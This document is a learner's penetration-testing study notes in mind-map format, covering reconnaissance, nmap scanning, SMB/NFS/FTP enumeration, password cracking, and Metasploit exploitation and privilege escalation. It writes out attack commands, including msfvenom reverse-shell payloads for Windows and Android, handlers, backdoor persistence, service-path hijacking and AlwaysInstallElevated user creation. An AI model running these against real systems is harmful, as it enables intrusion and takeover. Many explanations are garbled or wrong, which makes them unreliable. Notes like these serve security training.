---
markmap:
  colorScheme: dark
  theme: minimal
  layout: two-sided
---

# learning

## reconacens

### reconacens info
#### 1. domain
domain = the name of company or the location name on internet
#### 2. modules
modules = the modules is file that contian many commands that allow you to make exploit
#### 3. whois
whois = is tool use in collecting or know more about the orgnisation
#### 4. OSINT
OSINT = that info that any one can know it from socialmedia with 100% secur

### important frame work in reconacens
#### 1. importamt frame work
recon-ng
maltego
nuclei

### metadata
#### 1. info
metadate = most types of documantes have some metadate in them like .
#### 2. shape of metadata
pdf / doc,dot,docx / jpg,jpeg / html,htm / in microsoft power point eaxl word
#### 3. what can you get
you can get from the metadate : passe , the type of the OS , name of maneger

### tools to get metadata
#### 1. tool use to collect matedate
ExifTOOLs / FOCA / Strings

### google docks
#### 1. google doks
google doks = you can use it to sharch for any thing like
#### 2. commands
intitle:index.of passwd = to sea all things that contain password or "passwd"
site : orange.com = to sea all file of "orange"
site : orange.com type:pdf = to sea all file of "orange" but only from pdf only
#### 3. the url
https://www.exploit-db.com/google-hacking-database = to know the keywords in google haking data base

### web archive
#### 1. web archive
web archive = use to know the shape of any web in past
#### 2. the url
https://web.archive.org = to open the web archive

### maltego
#### 1. maltego
maltego = is a frame in linux use to orgnism the date
#### 2. maltego depend on
maltego depend on "transformars" and "theard partes" = each transformars have a special function
transformars = modulse
#### 3. where from
maltego is from the reconacens tools

### recon-ng
#### 1. recon-ng
recon-ng = its tool use in linux in get the date and in the reconacens
#### 2. commands
marketplace search "name of the modeual" = to know the useness of any command
marketplace install all = to install all modules to the command path
marketplace install "name of modules" = to install any moduls
modules load "modules name" = to open the path in recon-ng
write to "info" when you go to any modules to know the information
options set source "the source that you need" = to set the name of the profile of any one
run = to run the command
recon-web = to open the all profile that you get it and click on the ip address
options set "name of mudoles" True = to unably any modules
#### 3. the k and D
if the star on the "K" letter you need to the API key
if the star on the "D" letter you need to dependencies = you required something to open and make the command
#### 4. how to make
Takes each username from the profiles table and searches a variety of web sites for those users = to write the command

### subfinder
#### 1. subfinder
subfinder = its a tool that use to get the subfinder "finger print"
#### 2. commands
subfinder -d target.com -v

## scanning

### scanning info
#### 1. info
scaning = its requerd and response you send requred and get response
the scaning is inlegge
#### 2. gools
the gool of scaning = to learn and know about targets and find opening ports with inteacting
#### 3. what you need
you need to know the infastucural of the network you scaning
you need to know the OS of the target
you need to know the open ports on the network
#### 4. what you search on
when you make scan you search on
ports = you need to know the serves and the version and get the exploit of the port
vulnerbilities = you need to know the vulnerbilities "bugs" by search with the ports version

### type of scanning
#### 1. scanning type
type of scaning
network sweeping = to know the live hosts
network tracking = to know the network topology

### port scanning
#### 1. port scanning
know the TCP and UDP ports
OS fingerprint = to know the type of the OS and know the OS kernal
#### 2. some teps
if there are many websites in the same ip "hosting" you shoudlnot make scan on ip you make the scan on the "domian name"
if there are many ip address "host" in the same website you should make the scan on the ip address "host"

### TCP port scanning
#### 1. TCP
TCP = its use in send date and mails with 100% of accurancy which date send with out lose any of the date and with its organize
*(screenshot: Screenshot_20260525_170825_YouTube.jpg)*
*(screenshot: Screenshot_20260525_170842_YouTube.jpg)*
*(screenshot: Screenshot_20260525_170901_YouTube.jpg)*
*(screenshot: Screenshot_20260525_170944_YouTube.jpg)*

### UDP port scanning
#### 1. UDP
UDP = use to send your date and mails without accurancy and may you lose your date and take more time
*(screenshot: Screenshot_20260525_171143_YouTube.jpg)*
*(screenshot: Screenshot_20260525_171244_YouTube.jpg)*
*(screenshot: Screenshot_20260525_171500_YouTube.jpg)*
*(screenshot: Screenshot_20260525_171630_YouTube.jpg)*

### nmap
#### 1. nmap
in the first of scaning you need to discover the open ports
#### 2. use UDP scan
we use "-sU" = to make the UDP port scaning in nmap
nmap "ip address" = to make run to make the defuled nmap and is a TCP scan and self scan to the top 1000 port
#### 3. self scan
self scan = you send the SYN requst if i get SYN + ACH i will reset the port not share SYN + ACH
self scan and conect scan are from the TCP port scan
nmap -sS "ip address" = to open the self scan
#### 4. connect scan
conect scan = to make the scan with out reset to the end
nmap -sT "ip address" = to make a conect scan
#### 5. algoriesf scan
"ip address" -A = to make a defult algoriesf nmap scan
#### 6. bind skip
nmap -Pn "ip address" = to make the scan with disapple to ICNP and dont use the bind shell
#### 7. choose port
nmap -p"number of port" "the ip address of target" : to search for one port or more = you choose it
nmap -p"number of port","number of port" "the ip address of target" : to search for two port or more = you choose it
the state of the port is unknowen becouse the target is make a filter to the scan
#### 8. know OS
nmap -O "ip address" = to know the target OS
#### 9. port service
nmap -sV "ip address" = to know the version of the open port
#### 10. all ports
nmap -p- "ip address" = to make a scan on all ports
#### 11. hard scan
nmap -sV -sC -p- -T4 -v target_ip = to make a hard scan witn the nmap
#### 12. vrebosity
nmap -v "target ip" = to see what happen in the background "verbosity"
#### 13. the DNS
sudo nmap -sV -sC -v -T4 192.168.1.3 = to know the DNS of the domian
"the version of the port" exploit : to know the exploit of the port version in the browser

### timming in nmap
#### 1. timming in nmap
the timming start from T0 to the T5
nmap -T5 "ip address" = to make the scan in the fastest speed

### exclude scan in nmap
#### 1. exclude scan
nmap "ip address of the network "router"-10 " --exclude "ip address of the unwonted target" = to make a scan to the network and dont make scan to special ip in the network

### nmap usability features in running time
#### 1. nmap usability features in running time
p = turn on packet tracing
v = increase verbosity = to see and know what happen
d = incearse debuging level
when you pres the shift and the letter from this letters you will make the vice of the command
#### 2. save out put
nmap -sT -sV -p- 192.168.1.3 -oN mosalam.txt : to but the outbut in file "mosalam.txt"

### type of saving outbut in nmap
#### 1. normal
-oN "file name" = store to the outbut in a normal formate
#### 2. grepable
-oG "file name" = store the file in a grepable format : to can search in the file with grep
#### 3. XML
-oX "file name" = store the outbut in XML format
#### 4. script
-oS "file name" = store the file in script kiddie formate
#### 5. many types
-oA "file name" = store the file in many kind and shape of formate

### nmap script enginge
#### 1. go nmap script enginge
cd /usr/share/nmap/scripts/ : to go to the nmap scripts
#### 2. choose script
ls | grep http : to search on any servise in "nse" = nmap script enginge
#### 3. scan by vuln
nmap -sS 192.168.1.3 --script=vuln : to see all of the vulnerbilities on the target
#### 4. defult nmap scripts engine scan
nmap 192.168.1.3 -sC : to make a defult nmap scripts engine scan and give you the version of the port
#### 5. algoriesf
nmap 192.168.1.3 -A : to make a algoriesf scan
#### 6. choos top ports
nmap --top-ports 20 192.168.1.3 : to make a scan on the "20" top ports
#### 7. use script
nmap -sS 192.168.1.3 --script="name of the script" : to use a spacefic script

### nmap script enginge categories
#### 1. auth
auth = test on any authentication
#### 2. broadcast
broadcast = look on the target automaticialy
#### 3. brute
brute = conduct and make the brute-force
#### 4. discovery
discovery = info gathering
#### 5. exploit
exploit = acitivity all the exploit
#### 6. vuln
vuln = to show all the vulnerbilities in target
#### 7. malware
malware = to see all of the network malware
#### 8. save
save = not design to many carch on the target

### vulnerbilities scaning
#### 1. not all vulnerbilities lead to exploit
#### 2. vulnerbilities scaning
vulnerbilities scaning = to know there are any vulnerbilities "bugs" and the exploitation of the bug
#### 3. whate you need
in first = you need to see the version number and the protocal , behaviral ,configration
#### 4. vulnerbilities scaning by nessus
#### 5. nessus
curl --request GET --url 'https://www.tenable.com/downloads/api/v2/pages/nessus/files/Nessus-10.12.0-debian10_amd64.deb' --output 'Nessus-10.12.0-debian10_amd64.deb' = to get a nessus
service nessus = to get the service of nessus
#### 6. use nessus
you need to enbale tha nessusd service by use
sudo systemstl enable nessusd = to enable nessus
sudo systemstl start nessusd = to start nessus

### scaning to large skills
#### 1. scaning to large skills
scaning to large skills = you can make a scan to thousands of ip address in very small time
#### 2. masscan
masscan = is use when you need to make a scan in huge amount of ip address
#### 3. zemap
zemap = is use when you need to make a scan in huge amount of ip address
#### 4. impo frame work
the important tool to make a huge scan: masscan / zenmap

### masscan
#### 1. masscan
masscan = its a tool that use to make a huge scan in mamy ip address i very small time
#### 2. use masscan
masscan "network ip address" = to make a scan to a lage network
#### 3. hard scan
masscan "ip address" --rate 1000 -p1-65535 = to make a full scan with masscan

### pannal
#### 1. pannal
pannal = to make a connect with a port that relly use "22,80,23"
#### 2. use pannal
nc "ip address" "port number" = to make a pannal connection

### ping
#### 1. ping
ping = its use the ICMP protocal that is a echo and requst send to the targrt
#### 2. use ping
ping "ip address" = to make a ping connection with the target
#### 3. what is ICMP
ICMP = ICMP is Internet Control Message Protocol

### wire shark
#### 1. wire shark
wire shark = is from the important tool to the traffic analizes use to see the packtgas that you send or reseve and its give much detiels about the underground traffic
#### 2. use wire shark
ip.addr == 192.168.1.6 = to make afilter in the wire shark in any ip address
#### 3. use wire shark filter
you can make a filter to the protocals by used
"the name of protocal" = to make a filter to the protocal

### tcpdump
*(screenshot: Screenshot_20260528_181356_YouTube.jpg)*

## enumeration

### enumeration info
#### 1. enumeration info
enumeration = in a step to make a pentasting that you can make in after the scaning wchie you can get more info about the target

### NETBIOS
#### 1. NETBIOS
NETBIOS = network basic input output system that wiche is a service that make windows system to share or get files in the LAN
the NETBIOS = its a type of lan that apple the devices to communicate and share files
#### 2. NETBIOS ports
the NETBIOS you the following port
UDP 137 for name service
UDP 138 for datagram service
TCP 139 for session service

### nbtscan
#### 1. nbtscan
the nbtscan = its a tool that help you to get the open ports in the NETBIOS
#### 2. use nbtscan
nbtscan -v "ip address" = to make a scanon a lan

### enum4linux
#### 1. enum4linux
enum4linux = it a tool that we can use it to make all type of scan on the lan
#### 2. use enum4linux
enum4linux -a "ip address" = its use the enum4linux tools to to all scaning type on the lan

### the top 6 protocals to get the bug
#### 1. NFS
NFS = the network file system its happen in linux its you to share files in the nerwork and its work on the port 2049
#### 2. SMB
SMB = the sever message block dont need to the TCP 139 session service to work but its work on the port 445
#### 3. SNMP
SNMP = simple network mangage protocal its help you in manage the network and its depend on the community strings and its depend on the UDP scan and work on the port 161
#### 4. SMTP
SMTP = simple message transfare protocal its use in mails and its work on the port 25
#### 5. FTP
FTP = file transfar protocal its use to share and transfar data and files in the network and it work on the port 21
#### 6. SFTP
SFTP = SHH file transfar protocal its a FTP but the encrypted version

### smbmap
#### 1. smbmap
smbmap = its a tool that is use to know the the smb open or know
#### 2. use smbmap
smbmap -H 192.168.1.3 = to make a scan on any target and you can get its a password and a domian name
smbmap -H 192.168.1.3 -v = to know the type of OS on the target with 100% accurance
#### 3. use username and password
smbmap -u "target username" -p "target password" -H 192.168.1.3 = to use the username and the password of any machine

### community strings
#### 1. community strings
the SNMP depend on the community strings and MIB = manegment information base
community strings include
#### 2. type of community strings
puplic
previte

### snmp-check
#### 1. snmp-check
snmp-check = its
#### 2. use snmp-check
snmp-check is the most impo tool to get and use the snmp
snmp-check 192.168.1.3 = to make a scan with snmp

### NFS
#### 1. NFS
NFS = the network file system its happen linux its allow you to share files in the nerwork and its work on the port 2049
#### 2. use NFS
nmap -sU -sT -p2049 "ip address" = to make a scan on the ports of nfs
showmount -e 192.168.1.3 = to know what mount (files) that you can get it in your divese
mount -t nfs 192.168.1.3:/ mosalamx90 = to get all of file on the target ip address (root) "you must make a directory before get files"

### SMTP
#### 1. SMTP
SMTP = simple message transfare protocal its use in mails and its work on the port 25
#### 2. use SMTP
in firest we need to open a punner grabing
nc -nv "ip of target" 25 = to make a puneer grabinfg in the target with any port
when you in the punner graping you can use some features
#### 3. features
VRFY root = to search on the target on file

### FTP
#### 1. FTP
FTP = file transfar protocal its use to share and transfar data and files in the network
#### 2. use FTP
ftp 192.168.1.3 = to make a file transfar protocal connect
after connect if the anonymous login you use anonymous as passowrd and username to get access
#### 3. get file
you can get file from the ftp by use
get "file name" = to get file from the ftp
#### 4. put file
you can upload file to target by use
put "file name" to put file

### autorecon
#### 1. autorecon
autorecon tool = its use to make a scan with many tools on many ports
#### 2. use autorecon
sudo autorecon "ip address" --single-target = to make a full scan with autorecon

### goboster
#### 1. goboster
goboster = its a tool that is use to know there are any directory in the web
gobuster dir -u "the web url" -w /usr/share/wordlists/dirb/common.txt = to know there are any directory in the web
gobuster dir -u "the web url" -k -w /usr/share/wordlists/dirb/common.txt = to know there are any directory in the web

### hash-identifier
#### 1. hash-identifier
hash-identifier = is a tool that is use to know the type of the hash
#### 2. use hash-identifier
hash-identifier = to run the hash-identifier

### hashcat
#### 1. hashcat
sudo hashcat = is a tool that is use to crack any hash
#### 2. use hashcat
sudo hashcat -m 0 "file name" /usr/share/wordlists/rockyou.txt = to crack any hash

### john
#### 1. john
john = its a tool that can crack any password
#### 2. use john
we can use john by use
john --wordlist=/usr/share/wordlists/rockyou.txt "hash file" = to crack the password
john --wordlist=/usr/share/wordlists/rockyou.txt --rules "hash file" = to use many shape of the password

### smbclinet
#### 1. smbclinet
smbclient = to a tool that is used to know the share on any machien that have 445 port
smbclient -L //"ip adrees"/ -N = to know all of the search on the target
if you found an impo share you can use this command to go to the share
smbclient //"ip adrees"/"name of share" = to go to the share

## exploitation

### exploitation info
#### 1. exploitation info
exploatation = to attack the busnins and take acces
#### 2. becareful
becareful when you make a exploit bec the servece and the system may be turn off and the stability
becareful when you make the stability impacted
becareful when you make the integrity violated
becareful the data exposure with legal ramifications

### exploitation type
#### 1. type of exploitaion
server-side exploit
clint-side exploit
local privillege esclation exploit

### server-side exploitation
#### 1. server-side exploit
server-side exploit = you make a exploit without human interaction with the target
when you make a shell connect on any target you need to make this shell interactive by use
#### 2. interactive shell
python -c 'import pty; pty.spawn("/bin/bash")' = to swap and make your shell intercative

### clint-side exploitation
#### 1. clint-side exploit
clint-side exploit = you make a scan with a human interaction that you send to the target any thing and he open it you will get a access
#### 2. impo tools
the impo tool that help you to make a clint-side exploitaion is "msfvenom"

### local-side exploitation
#### 1. meanning
local-side exploitaion = local privillege esclation exploi
local privillege esclation exploit = to increace your access in the target and you permation
#### 2. how to do
if you get a access on any machine you need to make a local-side exploitation by know the system info and the version
#### 3. how to work
after you get a exploit and change it to a executable file by make to the exploit compiled you can make the process by use the compiler

### Public Exploitation
#### 1. meannig
You can make a public exploitation without the need for any framework.
Workflow Steps
#### 2. get info
First, you need to search for the service version in your browser.
GitHub is the best web source that provides you with exploits.
#### 3. how to make
Copy the exploit code and create a new file with a .py extension.
You may need to install required packages from the same source where you obtained the exploit.
#### 4. Customization & Payload
#### 5. shellcode
Modify the script settings or generate a shellcode.
Shellcode Definition = It is used in public exploitation and acts like a payload.
You can use msfvenom to create shellcode; refer to the exploit documentation for specific instructions.
Replace the existing shellcode in the exploit with your generated one, ensuring you remove the old characters.
#### 6. compilation
compilation = to change the exploit to can be used
#### 7. use compilation
if the bublic exploit file is c file you need to compilat it by use
gcc "file name" -o "the out put name" = ot compilat the file

### msfvenome
#### 1. msfvenom
msfvenom = its a important tool to make a clinet-side exploit and its you to make a payload
in msfvenom you need to use the modules "payloads" and you use the incoders that used to make a be bath to the bad charactars
#### 2. use msfvenom
msfvenom -l payloads = to see the payloads that you can use it in the msfvenom
msfvenom --list formats = to see all formate that you can output the payload in its shape
msfvenom --list platforms = to see all paltforms that you can use in msfvenom
msfvenom --list archs = to see all architecture that you can use in payload
#### 3. make windows payload
msfvenom -p windows/shell_reverse_tcp -a x86 --platform windows LHOST=192.168.1.2 LPORT=22 -f exe -o mosalam.exe = to make a payload for windows
#### 4. make android payload
msfvenom -p android/shell/reverse_tcp --platform android LHOST=192.168.1.2 LPORT=22 -e x86/shikata_ga_nai -i 4 -o mohamed.apk = to make a payload for windows with encoder
to make a lisnter you need to use netcat or metasploit frame work

### netcat msfvenom lisnter
#### 1. netcat lisnter
nc -nlvp "number of port that you use it in the payload" = to make a lisnter in the target

### metasploit lisnter
#### 1. use metasploit lisnter
use exploit/multi/handler = to open a lisnter in matesploit
show options = to know the reqired things
set lhost "you ip address" = to set your lhost "your ip address"
set lport "put any port" = to set any port you need
show targets = to see all targets that you can choose from it
set target "your target" = to set any target from the "show targets command"
show payloads = to see all payloads that you can use it
becareful!!! you must put the same payload and port that you put it in the payload

### metasploit
#### 1. metasploit
metasploit = its a frame work to make exploit and its contan many of the moduals , payloads ,exploits and auxilry
*(screenshot: Screenshot_20260604_013802_YouTube.jpg)*
#### 2. persistence
persistence = to make a back boor on target that allow you to make a connection in any time without need to make the steps from the first
#### 3. use meatsploit
in msf you need to know two letter
l = the hacker
r = the targer
/etc/init.d/postgresql start = to open the data base in msf
msfconsole = to open msf
msfdb init = to install the data base of msf
set exitonsession false = to make the msf dont close the session
sessions -u "number of session" = to make a upgrade to the session and change it from shell to meterpreter
show auxiliary = to see all of the auxiliary
use "name of moduals" = to use any moduals
previous = to use any last moudul that you use it
show info = to know the information about the modules
search "name of CVEs" = to make a search on the CVEs of the bug
multi/recon/local_exploit_suggester = its a exploit that use to know the most vulns that can make you a root

### searchsploit
#### 1. searchsploit
searchsploit = its a tool that is use to make a search in a exploit by use the version of the port
#### 2. use searchsploit
searchsploit "version of the open port" = to see the exploit
we can search with the cve or the version that the searchsploit get to you and search with metasploit

### payload
#### 1. payload
payload = its a file or a protocal that it happen after you get a access on the target and its increase your access

### type of payloads
#### 1. type of payloads
staged payloads
inline payloads
meterpreter payloads
*(screenshot: Screenshot_20260605_013534_YouTube.jpg)*

### staged payload
#### 1. staged payloads
staged payloads = its a payload happen in many parts in first its send small part of the payload and after that send the left payloads
#### 2. the shape of the staged payload
payload/windows/x64/shell/reverse_tcp

### inline payload
#### 1. inline payloads
inline payloads = its a payload that send all of payload in a same time (opposite of the staged payloads)
#### 2. the shape of the inline payload
payload/windows/x64/shell_reverse_tcp

### meterpreter payload
#### 1. meterpreter payloads
meterpreter payloads = its a custom payload that found on msf and its to crate new process and it work with TLS "transfare layer security"
#### 2. shape of meterpretar payload
meterpretar payload have to shape
first one: payload/windows/x64/meterpreter/reverse_tcp = meterpreter staged payload
seconde one: payload/windows/x64/meterpreter_reverse_tcp = meterpreter inline payload

## post exploitation

### post exploitation info
#### 1. post exploitation
post exploatation = to increace your access in the target and you permation
#### 2. setps
in post exploatation you make a enumeration but when you are on the machine
#### 3. enumeration
you need to know the system info by use
systeminfo = to know the system info
#### 4. persistence
persistence = to make a back boor on target that allow you to make a connection in any time without need to make the steps from the first

### local-exploit
#### 1. local-exploit
local-exploit = to increace your access in the target and you permation
#### 2. enumeration
you need to know the system info by use
systeminfo = to know the system info
#### 3. exploit
after you get a exploit and change it to a executable file by make to the exploit compiled you can make the process by use the compiler
#### 4. type of post exploitation
there are two types of the post exploitation
horizentali
virtical
#### 5. horizentali
horizentali = is a type of post exploitaion wiche you can can access with the same user or another user with the same permisions
#### 6. virtical
virtical = is a type of post exploitaion wiche you can can access with root permisoins

### persistence
#### 1. persistence
persistence = to make a back boor on target that allow you to make a connection in any time without need to make the steps from the first
#### 2. use persistence
you can know the persistence exploit that is allow you to connect with the target automaticle by use the exploit_suggester
after know the best persistence exploit you can set the session and tun it as a job
#### 3. metasploit modules
we can use post/multi/recon/persistence_suggester module to know the best persistence

### exploit suggester
#### 1. exploit suggester
exploit suggester = it a exploit in the metasploit to know the exploit that can rich you to be a root and its requred a session
#### 2. use exploit suggester
search in metasploit with exploitx_suggester and use it
set session "number of session" = to put the session

### compilation
#### 1. compilation
compilation = to change the exploit to executable file can be used
#### 2. use compilation
if the bublic exploit file is c file you need to compilat it by use
gcc "file name" -o "the out put name" = ot compilat the file
gcc -m32 "file name" -o "the out put name" = ot compilat the file with 32 bit

### pivoiting
#### 1. pivoting
pivoting = its a step in which if you have access on a device that has access to another network "network card" you use this step to take access on the other network
#### 2. how to use the pivoting
in the first you need to now the ip adress by use ipconfig command
now the network interface you can use run autoroute -h to use the another netword interface
after that you can use run autoroute -s "the network card ip" command to add a network to your device
#### 3. why we use it
because networks are divided into zones (segments)
you can't reach the internal network directly from outside
so you hack one device that's connected to both networks and use it as a bridge
#### 4. foothold
foothold = the first device you hack, its your starting point to pivot from
#### 5. dual-homed host
dual-homed host = a device connected to 2 networks or more, this is the device you use for pivoting
#### 6. tunneling
tunneling = sending your traffic through the hacked device so you can reach the hidden/internal network
#### 7. tools used
metasploit (autoroute, portfwd)
chisel
ssh tunneling
proxychaine
#### 8. simple example
you hack PC-A (connected to internet + internal network)
you can't reach internal network directly
so you use PC-A as a bridge to attack the internal network

### windows
#### 1. windows info, hotfix, architecture, network cards
os version = you need to know the os version to know its exploit
horfix = is like the updates that the target install it
archtectior = you need to know the arch is x64 or x86 to make privillege exploit
network cards = you need to know the network cards that can help you to get a access form one target to anoth target by use the vuln card
#### 2. netstat
netstat = its a tool that help you to see all open ports when you are get a access
netstat -ano = to see all ports
if the target listen on the local address 0.0.0.0 that means that the service work on any enterface (enterface = any dvice from the local network or out of the netword)
if the target listen on the local address 127.0.0.1 that is the service work on the dvice only like mysql or web page
if the target listen on the local address 192.168.1.1 that is means that the service work on the local network only
#### 3. metasploit windows privilege escalation
presistanse = to make a back boor on target that allow you to make a connection in any time without need to make the steps from the first
active directory = is the inter price infastructuar is use when you have a domian controlar in windows server its servire that used to contral on many device that get or give to any device access
you can use post/multi/recon/local_exploit_suggester = to get the exploits
after you get the exploit you can but the session number and run it
getsystem = to be a adminstrator
getuid = to know where are you in the system
#### 4. winpeas.exe
winpeas.exe = is a tool that is use to know the exploits and the cve that allow you to be a adminstrator
./winpeas.exe to open the winpeas.exe
#### 5. Unquoted Service Path
Unquoted Service Path = a bug in Windows that happens when the path of a service's executable file contains spaces and is not enclosed in double quotes (""). Because of this, Windows tries to guess the file's location by checking each space-separated segment as a possible executable, instead of reading the whole path at once. If this service runs with SYSTEM permissions, and an attacker has write access somewhere along that path, they can place a malicious file with a matching name. When the service starts, Windows will mistakenly execute the attacker's file instead of the real one — granting it SYSTEM-level permissions
wmic service get name,displayname,pathname,startmode |findstr /i auto |findstr /i /v "C:\Windows\" |findstr /i /v """ = to know all service that have a Unquoted Service Path
Get-WmiObject Win32_Service | Where-Object { $_.PathName -notlike '"*"' -and $_.PathName -notlike 'C:\Windows*' } | Select-Object Name, DisplayName, PathName = to know all service that have a Unquoted Service Path
icacls "service path" = to know that you have a permition to change on the service path
you can use the metasploit to know the unquoted service path by use exploit/windows/local/unquoted_service_path
vuln shape example: C:\Program Files\Custom Apps\My Service\service.exe
windows will guess: C:\Program.exe / C:\Program Files\Custom.exe / C:\Program Files\Custom Apps\My.exe / C:\Program Files\Custom Apps\My Service\service.exe (the real service)
to fix: put double quotes around the full path
#### 6. vulnerable service
vulnerable service = is a service that any user can change and edit on it and this service run as a system permition if its have any mess configration
tools: accesschk
.\accesschk.exe /accepteula
.\accesschk.exe -uwdqs Users c:\
.\accesschk.exe -uwcqv "Authenticated Users" c:\
.\accesschk.exe -uwdqs "Authenticated Users" c:\
.\accesschk.exe -uwcqv "Users" *
.\accesschk.exe -c "service name"
sc qc "service name" / sc config "service name" binpath= "path of your malicous file" / net stop "service name" / net start "service name"
metasploit modules: exploit/windows/local/service_permissions
#### 7. always install elevated
always install elevated = its a settings that allow the unprivated user to run microsoft windows installer package files MSI with system permition
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
msfvenom -p windows/adduser USER="user name" PASS="user password" -f msi -o "the output" = to add a user
msiexec /quiet /qn /i "your file path" = to run the service
metasploit modules: exploit/windows/local/always_install_elevated
#### 8. powerup
powerup = is a tool in windows that make a all for the windows
import-module .\PowerUp.ps1 / invoke-allchecks
Token/Privilege: Get-ProcessTokenGroup, Get-ProcessTokenPrivilege, Enable-Privilege
Service: Test-ServiceDaclPermission, Get-UnquotedService, Get-ModifiableServiceFile, Get-ModifiableService, Get-ServiceDetail, Set-ServiceBinaryPath, Invoke-ServiceAbuse, Write-ServiceBinary, Install-ServiceBinary, Restore-ServiceBinary
DLL Hijacking: Find-ProcessDLLHijack, Find-PathDLLHijack, Write-HijackDll
Registry: Get-RegistryAlwaysInstallElevated, Get-RegistryAutoLogon, Get-ModifiableRegistryAutoRun
Misc: Get-ModifiableScheduledTaskFile, Get-UnattendedInstallFile, Get-Webconfig, Get-ApplicationHost, Get-SiteListPassword, Get-CachedGPPPassword
Helpers: Get-ModifiablePath, Write-UserAddMSI, Invoke-WScriptUACBypass, Invoke-PrivescAudit

### linux
#### 1. linux info & netstat
os version / horfixs / archtectior / network cards (same meanings as windows section)
netstat = its a tool that help you to see all open ports when you are get a access
netstat -ano = to see all ports
0.0.0.0 = any enterface / 127.0.0.1 = the device only / local network address = local network only
#### 2. metasploit linux privilege escalation
presistanse = to make a back boor on target that allow you to make a connection in any time without need to make the steps from the first
you can use post/multi/recon/local_exploit_suggester = to get the exploits
after you get the exploit you can but the session number and run it
getuid = to know where are you in the system
#### 3. linpeas.sh
linpeas.sh = is a tool that is use to know the exploits and the cve that allow you to be a root
chmod +x linpeas.sh / ./linpeas.sh
#### 4. linEnum.sh
linEnum.sh = is a tool in kali that make a hard enumeration on the target
./linEnum.sh = to run the linEnum.sh